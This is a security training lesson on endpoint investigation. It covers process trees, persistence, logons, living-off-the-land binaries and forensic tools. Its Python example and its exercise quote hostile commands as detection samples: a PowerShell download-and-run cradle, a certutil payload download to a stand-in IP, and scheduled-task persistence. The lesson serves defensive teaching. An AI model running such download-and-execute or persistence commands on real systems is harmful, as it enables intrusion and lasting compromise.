---
title: Endpoint investigation
module: 3
position: 1
minutes: 30
objectives:
  - Investigate processes, persistence and logons
  - Use EDR and Sysmon data
  - Recognise living-off-the-land techniques
skills: [security-investigation-forensics]
sources:
  - title: "LOLBAS project"
    url: https://lolbas-project.github.io/
  - title: "Sysinternals Autoruns"
    url: https://learn.microsoft.com/en-us/sysinternals/downloads/autoruns
  - title: "Velociraptor documentation"
    url: https://docs.velociraptor.app/
---

## Why this matters

Most attacks happen on endpoints: a user opens a file, malware runs, credentials are stolen and the attacker moves on. Being able to read what a machine did, which processes ran, what was set to start automatically and who logged in, is the core investigative skill.

## What to look at

| Area | Questions | Data |
|---|---|---|
| **Processes** | What ran, launched by what, with which arguments? | Sysmon 1, 4688, EDR process trees |
| **Persistence** | What will run again after a reboot? | Run keys, services (7045), scheduled tasks (4698), WMI subscriptions, startup folder |
| **Logons** | Who logged in, how and from where? | 4624/4625 with logon types, RDP logs |
| **Network** | Which processes connected where? | Sysmon 3 and 22, EDR, firewall |
| **Files** | What was dropped or changed? | Sysmon 11, EDR, prefetch, MFT timestamps |
| **Credentials** | Was LSASS accessed? | Sysmon 10, EDR alerts |

## Reading a process tree

Suspicious patterns:

- An Office application, browser or PDF reader spawning `powershell.exe`, `cmd.exe`, `wscript.exe` or `mshta.exe`.
- `svchost.exe` with an unusual parent (it should be started by `services.exe`).
- Processes running from `AppData`, `Temp`, `ProgramData` or `C:\Users\Public`.
- Encoded or obfuscated command lines (`-enc`, long base64 strings, `^` and `+` concatenation).

```python
import base64

procs = [  # (pid, parent pid, image, command line)
    (500, 1, "services.exe", "services.exe"),
    (900, 500, "svchost.exe", "svchost.exe -k netsvcs"),
    (2100, 1800, "WINWORD.EXE", "WINWORD.EXE /n C:\\Users\\anna\\Downloads\\invoice.docm"),
    (2240, 2100, "powershell.exe", "powershell -nop -w hidden -enc " + base64.b64encode(
        "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')".encode("utf-16-le")).decode()),
    (2300, 2240, "rundll32.exe", "rundll32.exe C:\\Users\\anna\\AppData\\Local\\Temp\\upd.dll,Start"),
    (2410, 2300, "schtasks.exe", "schtasks /create /sc onlogon /tn Updater /tr C:\\Users\\anna\\AppData\\Local\\Temp\\upd.exe"),
]
by_pid = {p[0]: p for p in procs}

def tree(pid, depth=0):
    p = by_pid[pid]
    flags = []
    if "-enc" in p[3]:
        decoded = base64.b64decode(p[3].split("-enc ")[1]).decode("utf-16-le")
        flags.append(f"decoded: {decoded}")
    if "\\AppData\\" in p[3] or "\\Temp\\" in p[3]: flags.append("runs from user-writable folder")
    if p[2] == "powershell.exe" and by_pid.get(p[1], (0, 0, ""))[2] == "WINWORD.EXE": flags.append("Office spawned PowerShell")
    print("  " * depth + f"{p[2]} ({p[0]})" + ("  <-- " + " | ".join(flags) if flags else ""))
    for child in [q[0] for q in procs if q[1] == pid]:
        tree(child, depth + 1)

tree(2100)
```

```text
WINWORD.EXE (2100)
  powershell.exe (2240)  <-- decoded: IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1') | Office spawned PowerShell
    rundll32.exe (2300)  <-- runs from user-writable folder
      schtasks.exe (2410)  <-- runs from user-writable folder
```

The story is clear: a macro document launched hidden PowerShell that downloaded and ran a script, which loaded a DLL from Temp and created a scheduled task to survive reboot. Next steps: find the download source, other hosts that contacted it, and whether credentials were touched.

## Living off the land

Attackers often use built-in Windows tools (**LOLBins**) because they're signed and trusted: `powershell`, `certutil` (downloads), `bitsadmin`, `rundll32`, `regsvr32`, `mshta`, `wmic`, `schtasks`, `net`, `nltest`. The **LOLBAS** project catalogues them. Detect by **context**: unusual parents, arguments, network connections and timing, not by the tool's name alone.

## Tools

- **EDR consoles**: process trees, timelines, isolation, remote shell.
- **Sysinternals**: Process Explorer, Autoruns (all persistence locations in one view), TCPView.
- **Velociraptor** (free): collect artefacts and hunt across thousands of endpoints with queries.
- **KAPE** and **Eric Zimmerman's tools** for collecting and parsing forensic artefacts.

## Common mistakes

- **Rebooting or reimaging before collecting evidence.**
- **Checking only one persistence location.**
- **Ignoring parent–child relationships.**
- **Trusting process names** (`svchost.exe` running from `AppData` isn't the real one).
- **Investigating only the first host** without checking for lateral movement.

## Try it

You find `certutil.exe -urlcache -split -f http://198.51.100.7/p.txt C:\ProgramData\p.exe` launched by `cmd.exe` whose parent is `w3wp.exe` (IIS). What does this suggest?

Possible answer: the web server process spawned a shell that used `certutil` to download an executable into ProgramData. That's typical of a web shell or an exploited web application. Treat it as a compromised server: isolate, look for web shell files in the site directories, review IIS logs for the exploit request, and check for further persistence and lateral movement.

## Summary

- Investigate endpoints through processes, persistence, logons, network activity, files and credential access.
- Read process trees for suspicious parents, paths and encoded commands; decode obfuscation.
- Attackers live off the land with signed tools, so detect by context; collect evidence before cleaning up.

## Key terms

- **Process tree:** Parent–child relationships between processes.
- **Persistence:** Mechanisms that let malware survive reboots.
- **LOLBin:** A legitimate system binary abused by attackers.
- **Web shell:** A malicious script on a web server giving remote command execution.
- **Velociraptor:** An open-source endpoint visibility and forensics tool.
